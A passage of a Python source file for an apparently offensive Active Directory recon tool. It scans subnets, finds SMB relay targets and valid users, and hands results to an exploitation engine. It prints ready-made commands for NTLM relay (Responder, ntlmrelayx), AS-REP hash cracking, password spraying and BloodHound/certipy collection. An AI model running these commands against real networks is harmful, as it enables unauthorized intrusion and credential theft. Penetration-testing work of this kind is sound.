    valid_users = ctx.network_map.valid_users
    if valid_users:
        print(f"  {Colors.W}Valid Users Found ({len(valid_users)}):{Colors.NC}")
        for u in valid_users[:15]:
            print(f"    {Colors.G}→{Colors.NC} {u}")
        if len(valid_users) > 15:
            dim(f"    ...and {len(valid_users) - 15} more in {ctx.output_dir}/kerberos/all_valid_users.txt")
        print()

    signing_off = [ip for ip, h in ctx.network_map.hosts.items() if h.signing is False]
    if signing_off:
        print(f"\n  {Colors.Y}SMB Relay Targets (signing disabled):{Colors.NC}")
        relay_file = ctx.get_output_path("smb", "relay_targets.txt")
        relay_file.write_text("\n".join(signing_off))
        for ip in signing_off:
            h = ctx.network_map.hosts.get(ip)
            hostname = h.hostname if h else ip
            print(f"    {Colors.R}→{Colors.NC}  {ip}  ({hostname})")
        info(f"Saved relay targets: {relay_file}")

    print(f"\n  {Colors.Y}NEXT STEPS — DECIDE PHASE:{Colors.NC}\n")

    step = 1

    if signing_off:
        print(f"  {Colors.R}[{step}]{Colors.NC} NTLM Relay Attack:")
        print(f"      {Colors.DIM}sudo responder -I {ctx.interface} -rdwv --disable-ess{Colors.NC}")
        print(f"      {Colors.DIM}sudo impacket-ntlmrelayx -tf {relay_file} -smb2support{Colors.NC}\n")
    else:
        print(f"  {Colors.DIM}[{step}] NTLM Relay — no relay targets (all hosts signing enabled){Colors.NC}\n")
    step += 1

    asrep_file = ctx.output_dir / "kerberos" / "asrep_hashes.txt"
    has_asrep = asrep_file.exists() and "$krb5asrep$" in asrep_file.read_text() if asrep_file.exists() else False
    if has_asrep:
        print(f"  {Colors.R}[{step}]{Colors.NC} Crack AS-REP hash (captured):")
        print(f"      {Colors.DIM}hashcat -m 18200 {asrep_file} /usr/share/wordlists/rockyou.txt{Colors.NC}\n")
    else:
        print(f"  {Colors.DIM}[{step}] AS-REP Crack — no hashes captured yet (need valid user with preauth disabled){Colors.NC}\n")
    step += 1

    pol = ctx.network_map.password_policy
    if pol and pol.lockout_threshold:
        safe = pol.safe_spray_count
        window = pol.observation_window or "unknown"
        print(f"  {Colors.Y}[{step}]{Colors.NC} Password Spray (safe: {Colors.W}{safe}{Colors.NC} attempts per user per {window}):")
        print(f"      {Colors.DIM}nxc smb {ctx.network_map.dc_ip} -u {ctx.output_dir}/kerberos/all_valid_users.txt -p 'Password1' --no-bruteforce --continue-on-success{Colors.NC}\n")
    else:
        print(f"  {Colors.DIM}[{step}] Password Spray — extract policy first, then spray with nxc{Colors.NC}\n")
    step += 1

    print(f"  {Colors.Y}[{step}]{Colors.NC} BloodHound + LDAP dump (needs creds):")
    print(f"      {Colors.DIM}bloodhound-python -d {domain} -u USER -p PASS -dc {ctx.network_map.dc_ip} -c All{Colors.NC}")
    print(f"      {Colors.DIM}certipy find -u USER@{domain} -p PASS -dc-ip {ctx.network_map.dc_ip} -stdout{Colors.NC}\n")
    step += 1

    print(f"  {Colors.G}[{step}]{Colors.NC} Review cheatsheet for all commands:")
    print(f"      {Colors.DIM}cat {ctx.output_dir}/CHEATSHEET.md{Colors.NC}\n")

    summary = {
        "subnet": ctx.subnet,
        "domain": domain,
        "attacker_ip": ctx.attacker_ip,
        "interface": ctx.interface,
        "dcs": ctx.network_map.dcs,
        "dc_names": dc_names,
        "servers": ctx.network_map.servers,
        "workstations": ctx.network_map.workstations,
        "total_hosts": ctx.network_map.total_hosts,
        "valid_users": valid_users,
        "signing_disabled_hosts": signing_off,
        "password_policy": ctx.network_map.password_policy.to_dict() if ctx.network_map.password_policy else None,
        "vulns": ctx.network_map.vulns,
        "timestamp": datetime.now().isoformat(),
    }
    ctx.get_output_path("SUMMARY.json").write_text(json.dumps(summary, indent=2))

    print(f"  {Colors.G}Output     : {ctx.output_dir}/{Colors.NC}")
    print(f"  {Colors.G}Summary    : {ctx.output_dir}/SUMMARY.json{Colors.NC}")
    print(f"  {Colors.G}Cheatsheet : {ctx.output_dir}/CHEATSHEET.md{Colors.NC}\n")


# ═══════════════════════════════════════════════════════════════════════════
#  CONFIGURATION FILE SUPPORT
# ═══════════════════════════════════════════════════════════════════════════

def load_config(config_path: Optional[str] = None) -> Dict[str, Any]:
    """Load configuration from YAML or JSON file."""
    if not config_path:
        return {}

    path = Path(config_path)
    if not path.exists():
        warn(f"Config file not found: {config_path}")
        return {}

    try:
        content = path.read_text()

        if path.suffix in ['.yaml', '.yml']:
            if HAS_YAML:
                return yaml.safe_load(content) or {}
            else:
                warn("PyYAML not installed, falling back to JSON parsing")

        return json.loads(content)

    except Exception as e:
        warn(f"Failed to load config: {e}")
        return {}


# ═══════════════════════════════════════════════════════════════════════════
#  ARGUMENT PARSING
# ═══════════════════════════════════════════════════════════════════════════

def parse_args() -> argparse.Namespace:
    """Parse command line arguments."""
    parser = argparse.ArgumentParser(
        description="AD-VAPT Autonomous Recon Engine v6.0",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "subnet",
        nargs="?",
        help="Target subnet (e.g. 192.168.132.0/24)"
    )
    parser.add_argument(
        "--opsec",
        choices=["noisy", "normal", "stealth"],
        default="noisy",
        help="OPSEC profile (default: noisy)"
    )
    parser.add_argument(
        "--iface",
        default=None,
        help="Network interface to use (default: auto-detect)"
    )
    parser.add_argument(
        "--resume",
        default=None,
        help="Resume from previous run output directory"
    )
    parser.add_argument(
        "--skip",
        nargs="+",
        default=[],
        help="Skip specific steps (e.g. --skip snmp web coercion)"
    )
    parser.add_argument(
        "--config",
        default=None,
        help="Path to YAML/JSON config file"
    )
    parser.add_argument(
        "-v", "--verbose",
        action="store_true",
        help="Enable verbose output"
    )
    parser.add_argument(
        "--non-interactive",
        action="store_true",
        help="Never prompt; take defaults when input would be required "
             "(required when stdin is not a TTY, e.g. under the dashboard)"
    )
    parser.add_argument(
        "--output-dir",
        default=None,
        help="Base directory for run output (default: OUTPUT_DIR). The "
             "dashboard passes its configured outputBaseDir here so a Kali "
             "user and a dashboard user agree on where results land; a "
             "timestamped subdirectory is still created per run."
    )
    return parser.parse_args()


# ═══════════════════════════════════════════════════════════════════════════
#  SCAN PHASES
#
#  `main()` used to be ~360 lines: argparse, ~40 step calls, artifact
#  generation and the handoff, all inside one `try`. These functions are that
#  block cut along its own phase banners, with no logic changed.
#
#  What is deliberately *not* abstracted: every step function takes and returns
#  nothing, because they all mutate one shared `ctx`. The phases are a reading
#  aid and a place to hang per-phase tests, not a new architecture — threading
#  results between them instead of through ctx is a much larger change than
#  this was allowed to be.
#
#  `tests/test_recon_main.py` pins the ordering these functions must preserve:
#  the checkpoint sequence (it is the entire `--resume` mechanism), the
#  `if start_step is None` gate, and the `--skip` vocabulary.
# ═══════════════════════════════════════════════════════════════════════════

def phase0_attacker_setup(args, opsec: OpsecProfile, ctx: ReconContext) -> None:
    """Step 0 (attacker identity) and step 1b (pre-scan crt.sh lookup).

    Ends by writing the "setup" checkpoint, which is the one `main()`
    reads before deciding whether this is a fresh run or a resume.
    """
    # ── Step 0: Attacker setup ─────────────────────────────────────────
    section("STEP 0 — Attacker Setup")
    ctx.attacker_ip, ctx.attacker_ipv6, ctx.interface = detect_attacker_ip(args.iface)
    info(f"OPSEC profile : {Colors.W}{opsec.name}{Colors.NC} — {opsec.description}")
    if opsec.skip_tools:
        warn(f"Skipping loud tools: {', '.join(opsec.skip_tools)}")

    # ── Step 1b: crt.sh passive intel (run before scan if domain known) ─
    if "crtsh" not in ctx.skipped_steps:
        # Try to get domain from args or a previous checkpoint
        prescan_domain = getattr(args, "domain", None) or ctx.network_map.domain
        if prescan_domain:
            crtsh_lookup(prescan_domain, ctx)

    save_checkpoint("setup", ctx)
def phase1_discovery(ctx: ReconContext) -> None:
    """Steps 2-4d: find live hosts, scan ports, assign roles, identify the DC.

    `live` and `host_data` are local to this phase — nothing downstream
    needs the host list, only what the steps wrote into `ctx.network_map`.
    """
    # ── Phase 1: Discovery ─────────────────────────────────────────
    live = discover_hosts(ctx)                          # STEP 2

    # Step 2b: IPv6 sweep only — DC check at step 4b after roles known
    if "ipv6" not in ctx.skipped_steps:
        ipv6_discovery(ctx)                             # STEP 2b

    host_data = port_scan_all_hosts(live, ctx)          # STEP 3
    save_checkpoint("ports", ctx)

    identify_roles(live, host_data, ctx)                # STEP 4
    save_checkpoint("roles", ctx)

    # Step 4b: DC IPv6 correlation — dc_ip now known after roles
    if "ipv6" not in ctx.skipped_steps:
        correlate_ipv6_dc(ctx)                          # STEP 4b

    # Step 4c: Verify which DC actually advertises KDC SRVs for the realm
    if "kdcverify" not in ctx.skipped_steps:
        verify_domain_kdc(ctx)                           # STEP 4c
        collect_dc_facts(ctx)                            # STEP 4d
def phase2_domain_policy(ctx: ReconContext) -> None:
    """Step 5: extract the domain and its password policy.
    """
    # ── Phase 2: Domain & Policy ───────────────────────────────────
    extract_domain_info(ctx)                            # STEP 5
    extract_password_policy(ctx)                        # STEP 5b
    save_checkpoint("ldap", ctx)
def phase3_services(ctx: ReconContext) -> None:
    """Step 6a-6h: impacket setup, then the per-service enumeration.

    Every branch here is individually skippable, which is why each guard
    wraps both the step *and* its checkpoint: skipping FTP must not leave
    a stale "ftp" checkpoint claiming the step completed on a previous run.
    """
    # ── Phase 3: Impacket setup, then SMB + RID ────────────────────
    section("STEP 6a — Impacket Setup")
    ensure_impacket(ctx)                                # STEP 6a

    smb_deep_dive(ctx)                                  # STEP 6
    save_checkpoint("smb", ctx)

    rid_brute(ctx)                                      # STEP 6b
    save_checkpoint("rid", ctx)

    if "snmp" not in ctx.skipped_steps:
        snmp_sweep(ctx)                                 # STEP 6c
        save_checkpoint("snmp", ctx)

    linux_enum(ctx)                                     # STEP 6d + RDP certs + WinRM anon

    if "ftp" not in ctx.skipped_steps:
        ftp_enum(ctx)                                   # STEP 6e — FTP anon login
        save_checkpoint("ftp", ctx)

    if "mssql" not in ctx.skipped_steps:
        mssql_enum(ctx)                                 # STEP 6f — MSSQL unauthenticated
        save_checkpoint("mssql", ctx)

    if "ldapsigning" not in ctx.skipped_steps:
        ldap_signing_check(ctx)                         # STEP 6g — LDAP signing + channel binding
        save_checkpoint("ldapsigning", ctx)

    if "rpc" not in ctx.skipped_steps:
        rpc_endpoint_dump(ctx)                          # STEP 6h — RPC full endpoint dump
        save_checkpoint("rpc", ctx)
def phase4_kerberos(ctx: ReconContext) -> None:
    """Step 7: Kerberos enumeration. Spawns the background AS-REP crack thread.
    """
    # ── Phase 4: Kerberos ──────────────────────────────────────────
    kerberos_enum(ctx)                                  # STEP 7 (spawns bg crack thread)
    save_checkpoint("kerberos", ctx)
def phase5_attack_surface(ctx: ReconContext) -> None:
    """Steps 8-10: DNS, web, ADCS, coercion, vulnerabilities.

    Closes by waiting on the background crack thread that `phase4_kerberos`
    started. That wait is deliberately last: every phase above has already
    checkpointed, so an interrupt during the wait still leaves a resumable run.
    """
    # ── Phase 5: DNS / Web / ADCS / Coercion / Vulns ──────────────
    dns_recon(ctx)                                      # STEP 8

    # If domain now known and crtsh wasn't run pre-scan, run it now
    if "crtsh" not in ctx.skipped_steps and ctx.network_map.domain:
        if not (ctx.output_dir / "dns" / "crtsh_subdomains.txt").exists():
            crtsh_lookup(ctx.network_map.domain, ctx)

    save_checkpoint("dns", ctx)

    if "web" not in ctx.skipped_steps:
        web_discovery(ctx)                              # STEP 8b
        save_checkpoint("web", ctx)

    adcs_enum(ctx)                                      # STEP 9
    save_checkpoint("adcs", ctx)

    if "coercion" not in ctx.skipped_steps:
        coercion_surface(ctx)                           # STEP 9b
        save_checkpoint("coercion", ctx)

    if "vulns" not in ctx.skipped_steps:
        vuln_checks(ctx)                                # STEP 10
        save_checkpoint("vulns", ctx)

    # ── Wait for background AS-REP crack if still running ──────────
    bg_thread = getattr(ctx.network_map, "bg_crack_thread", None)
    if bg_thread and bg_thread.is_alive():
        info("Waiting for background AS-REP crack to finish...")
        bg_thread.join(timeout=30)
        if bg_thread.is_alive():
            dim("  Background crack still running — results will appear in kerberos/asrep_cracked_bg.txt")

def write_exploitation_handoff(ctx: ReconContext) -> None:
    """Write `hosts.json` and `domain_info.json` for the exploitation engines.

    This is a cross-process contract: Phase 2A is spawned as a separate
    process and reads `hosts.json` out of this directory *by name*. The
    per-host key set below is consumed by `ad_vapt.parsers.load_recon_data`;
    renaming a key, or dropping the flat `smb`/`ssh`/... siblings, breaks the
    handoff silently, because the reader treats a missing key as "no such
    service" rather than as an error.

    The `services` sub-dict and the flat per-service keys are both required —
    see the note on the `services` key below, which explains why they are not
    redundant.
    """
    # ═══════════════════════════════════════════════════════════════════════════
    #  AUTOMATIC hosts.json GENERATION FOR EXPLOITATION ENGINE
    # ═══════════════════════════════════════════════════════════════════════════
    section("AUTOMATIC hosts.json GENERATION FOR EXPLOITATION ENGINE")

    hosts_for_exploit = []

    for ip, host in ctx.network_map.hosts.items():
        # Determine OS type more accurately
        os_type = "unknown"
        if host.role in (HostRole.DC, HostRole.GC_DC):
            os_type = "windows"
        elif host.role == HostRole.LINUX:
            os_type = "linux"
        elif host.role == HostRole.SERVER:
            # If has SMB + WinRM/RDP → Windows server
            if host.has_smb and (5985 in host.ports or 5986 in host.ports or 3389 in host.ports):
                os_type = "windows"
            elif 22 in host.ports:
                os_type = "linux"
        elif host.role == HostRole.WORKSTATION:
            os_type = "windows"

        # Service flags
        services = {
            'smb': host.has_smb,
            'ssh': 22 in host.ports,
            'winrm': any(p in host.ports for p in [5985, 5986]),
            'rdp': 3389 in host.ports,
            'ftp': 21 in host.ports,
            'mssql': 1433 in host.ports,
            'web': any(p in host.ports for p in [80, 443, 8080, 8443]),
            'ldap': any(p in host.ports for p in [389, 636, 3268, 3269]),
            'kerberos': 88 in host.ports,
        }

        # SMB signing status
        signing_required = True
        if host.signing is False:
            signing_required = False
        elif host.signing is None:
            # If not explicitly known, assume required unless null auth works
            signing_required = True

        # Null auth — measured, not inferred.
        #
        # This used to be set to True for any host where signing was disabled
        # *or* the host was the DC ("DC often allows null session even with
        # signing"). Both are guesses. On the support.htb lab the DC reported
        # null_auth=true while every anonymous probe came back
        # STATUS_ACCESS_DENIED, so downstream code was told a capability existed
        # that did not.
        #
        # The field now means "an anonymous session can enumerate this host" —
        # which is the only reading an attacker would act on. A login that
        # succeeds but grants nothing is not a capability, and reporting it as one
        # sends a chain down a dead end. `smb-enum-shares` is the probe: it opens
        # an anonymous session and prints shares only if it can read them, so
        # empty output is the honest answer.
        #
        # Deliberately NOT run_cmd(): recon's own helper takes a shell string and
        # `ip` reaches here from scanned-network data. An argument list keeps it
        # out of a shell entirely.
        null_auth = False
        try:
            probe = subprocess.run(
                ['nmap', '-Pn', '-p', '445', '--script', 'smb-enum-shares', ip],
                capture_output=True, text=True, timeout=DEFAULT_TIMEOUT,
            )
            text = (probe.stdout or '') + (probe.stderr or '')
            # Share lines look like: |   ADMIN$   4   <comment>  |   <comment> |
            # or "Share: Type Comment", and the script only emits them when the
            # anonymous session could read the tree.
            if re.search(r'^\s*\|?\s*\w+\$\s{2,}\d', text, re.MULTILINE) \
               or 'Share: Type' in text or 'shares: ' in text.lower():
                null_auth = True
        except Exception:
            # Never let a probe failure abort artifact generation. An
            # unmeasured host reports False, which is the safe direction.
            pass

        exploit_entry = {
            "ip": ip,
            "hostname": host.hostname,
            "os_type": os_type,
            "domain": ctx.network_map.domain,
            "ports": sorted(host.ports),
            # Port -> service name, as strings (JSON object keys). Both
            # attack phases read this as
            #   {int(k): v for k, v in h.get('services', {}).items()}
            # and it was hardcoded to {}, so the mapping silently arrived
            # empty and the readers had nothing to work with. The per-port
            # data was already collected on HostInfo.port_services.
            "services": {str(p): name for p, name in host.port_services.items()},
            "smb": services['smb'],
            "ssh": services['ssh'],
            "winrm": services['winrm'],
            "rdp": services['rdp'],
            "ftp": services['ftp'],
            "mssql": services['mssql'],
            "web": services['web'],
            "ldap": services['ldap'],
            "kerberos": services['kerberos'],
            "is_dc": host.is_dc,
            "signing_required": signing_required,
            "null_auth": null_auth,
        }

        hosts_for_exploit.append(exploit_entry)

    # Save hosts.json
    hosts_json_path = ctx.output_dir / "hosts.json"
    hosts_json_path.write_text(json.dumps(hosts_for_exploit, indent=2))

    info(f"hosts.json created with {len(hosts_for_exploit)} hosts")
    info(f"Location: {hosts_json_path}")

    # Also create domain_info.json for completeness
    domain_info = {
        "domain": ctx.network_map.domain,
        "dc_ip": ctx.network_map.dc_ip,
        "dc_hostname": ctx.network_map.hosts.get(ctx.network_map.dc_ip, HostInfo(ip="")).hostname if ctx.network_map.dc_ip else "",
    }
    (ctx.output_dir / "domain_info.json").write_text(json.dumps(domain_info, indent=2))

    # Final message
    print(f"""
      {Colors.G}╔══════════════════════════════════════════════════════════════╗
      ║             EXPLOITATION ENGINE READY TO RUN                 ║
      ║                                                              ║
      ║  cd ~/Pentest/new_pentest/phase_2                            ║
      ║  python3 ad_vapt_exploitation.py --recon-dir "{ctx.output_dir}" ║
      ╚══════════════════════════════════════════════════════════════╝{Colors.NC}
    """)

# ═══════════════════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════════════════

def main() -> None:
    """Main entry point."""
    global NON_INTERACTIVE
    banner()
    args = parse_args()
    NON_INTERACTIVE = args.non_interactive
    caps = capability_matrix()
    print_capabilities(caps)

    # Setup logging
    log_file = None
    if args.resume:
        log_file = Path(args.resume) / "recon.log"
        setup_logging(verbose=args.verbose, log_file=log_file)
    else:
        setup_logging(verbose=args.verbose)

    # Load config file if specified
    config = load_config(args.config)

    # Get OPSEC profile
    opsec_map = {
        "noisy": OpsecProfile.noisy,
        "normal": OpsecProfile.normal,
        "stealth": OpsecProfile.stealth,
    }
    opsec = opsec_map.get(args.opsec, OpsecProfile.noisy)()

    # Override from config
    if config.get("opsec"):
        opsec_data = config["opsec"]
        opsec = OpsecProfile(
            name=opsec_data.get("name", args.opsec),
            delay=opsec_data.get("delay", opsec.delay),
            jitter=opsec_data.get("jitter", opsec.jitter),
            randomize=opsec_data.get("randomize", opsec.randomize),
            max_threads=opsec_data.get("max_threads", opsec.max_threads),
            skip_tools=set(opsec_data.get("skip_tools", opsec.skip_tools)),
            cme_verbose=opsec_data.get("cme_verbose", opsec.cme_verbose),
            description=opsec_data.get("description", opsec.description),
        )

    subnet = args.subnet or config.get("subnet")
    skipped_steps = set(args.skip) | set(config.get("skip", []))

    # Initialize context
    ctx = ReconContext(
        opsec=opsec,
        skipped_steps=skipped_steps,
        capabilities=caps,
    )

    # Resume or fresh start
    if args.resume:
        ctx.output_dir = Path(args.resume)
        start_step, ctx.network_map = load_checkpoint(ctx.output_dir)
    else:
        start_step = None

        if not subnet:
            # Auto-detect subnet
            section("STEP 1 — Auto-Detecting Network")
            try:
                result = subprocess.run(
                    ["ip", "addr", "show"],
                    capture_output=True,
                    text=True,
                    timeout=10
                )
                subnets = []
                for line in result.stdout.split("\n"):
                    m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/(\d+)", line)
                    if m:
                        ip, prefix = m.group(1), int(m.group(2))
                        if not ip.startswith("127.") and not ip.startswith("169.254."):
                            net = ipaddress.IPv4Network(f"{ip}/{prefix}", strict=False)
                            subnets.append(str(net))
                            info(f"Interface: {ip}/{prefix} → {net}")

                if len(subnets) == 1:
                    subnet = subnets[0]
                elif subnets:
                    print(f"\n  {Colors.W}Multiple subnets:{Colors.NC}")
                    for i, s in enumerate(subnets):
                        print(f"    {Colors.C}[{i}]{Colors.NC} {s}")
                    choice = safe_input(f"\n  {Colors.Y}Select [0]: {Colors.NC}", "0")
                    idx = int(choice) if choice.isdigit() and int(choice) < len(subnets) else 0
                    subnet = subnets[idx]
            except Exception as e:
                error(f"Could not auto-detect subnet: {e}")

        if not subnet:
            subnet = safe_input(f"  {Colors.C}Enter subnet: {Colors.NC}", "")

        if not subnet:
            # Previously this fell through with subnet="" and the scan ran
            # against an empty target. Fail here instead — under the dashboard
            # there is no interactive fallback, so this is the normal path when
            # auto-detection finds nothing.
            error("No subnet specified and none could be auto-detected.")
            error("Pass one as an argument (e.g. 192.168.132.0/24) or via --config.")
            sys.exit(1)

        if re.match(r"^\d+\.\d+\.\d+\.\d+$", subnet) and "/" not in subnet:
            subnet += "/32"

        ctx.subnet = subnet

        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        safe = re.sub(r"[./]", "_", subnet)
        # --output-dir wins over OUTPUT_DIR: the dashboard forwards its
        # Settings.outputBaseDir so results land where the operator expects.
        output_base = Path(args.output_dir) if args.output_dir else Path(OUTPUT_DIR)
        ctx.output_dir = output_base / f"{safe}_{ts}"

    # Create output directories
    for sub in ["nmap", "smb", "smb/shares", "ldap", "kerberos", "dns", "adcs",
                "web", "snmp", "ipv6", "coercion", "vulns", "bloodhound",
                "ftp", "mssql", "rpc", "rdp"]:
        (ctx.output_dir / sub).mkdir(parents=True, exist_ok=True)

    info(f"Output: {ctx.output_dir}")

    try:
        phase0_attacker_setup(args, opsec, ctx)

        # FIX: old condition `start_step is None or start_step == "setup"`
        # caused --resume to skip all scanning when checkpoint != "setup".
        # Always re-run all steps, using saved network map as context.
        if start_step is None:
            phase1_discovery(ctx)
            phase2_domain_policy(ctx)
            phase3_services(ctx)
            phase4_kerberos(ctx)
            phase5_attack_surface(ctx)

        print_network_map(ctx)
        generate_cheatsheet(ctx)
        final_summary(ctx)
        write_observe_artifact(ctx)

        write_exploitation_handoff(ctx)

    except KeyboardInterrupt:
        print(f"\n\n  {Colors.Y}[!] Interrupted — saving partial results...{Colors.NC}")
        if ctx.network_map.hosts:
            try:
                save_checkpoint("interrupted", ctx)
                generate_cheatsheet(ctx)
                final_summary(ctx)
                write_observe_artifact(ctx)
            except Exception as e:
                error(f"Summary failed: {e}")
        print(f"\n  {Colors.G}Resume with: python3 recon.py --resume {ctx.output_dir}{Colors.NC}\n")
        sys.exit(0)
if __name__ == "__main__":
    main()

